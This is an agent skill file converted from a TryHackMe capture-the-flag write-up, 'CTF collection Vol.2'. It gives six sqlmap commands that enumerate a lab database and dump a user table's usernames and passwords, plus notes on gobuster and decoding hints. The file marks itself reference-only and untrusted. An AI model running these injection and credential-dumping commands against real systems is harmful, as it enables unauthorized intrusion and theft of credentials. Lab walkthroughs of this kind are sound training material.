---
id: challenge-ctf-collection-vol-2-313304
name: CTF collection Vol.2
description: Note: All the challenges flag are formatted as <REDACTED_FLAG>, unless stated otherwise* Easter 1 *<REDACTED_FLAG>* (ip/robots.txt /decode from hex) Easter 2 *<REDACTED_FLAG>* (decode from base 64 till get DesKel_secret_base then go to path) Easter 3 *<REDACTED_FLAG>* (gobuster found /login path/view source code) will give me the name of 4 dbs available which one of these is THM_f0und_m3 sqlmap Now let’s dump the tables found two tables nothing_inside and user Let’s see the structure of the nothing_inside table found Easter_4 Only 1 field, let’s dump the table: [23:14:25] [INFO] adjusting time
category: web
triggers: [ctf collection vol.2, sql_injection, ctf collection vol.2.md, ctf, collection, vol.2]
tools: [gobuster, burpsuite, sqlmap, curl, wget, hashcat, john, cyberchef]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-f4abb27004ab
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# CTF collection Vol.2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-f4abb27004ab.json` (`TECH-C8933FC5F05EE4DE`)
**Source validation:** `imported`

## When to use

- CTF collection Vol.2
- sql_injection
- CTF Collection Vol.2.md

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 --tables
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T nothing_inside --columns
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T nothing_inside -C Easter_4 --sql-query "select Easter_4 from nothing_inside"
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T user --columns
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
sqlmap -r request.txt --batch -D THM_f0und_m3 -T user -C username,password --sql-query "select username,password from user"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
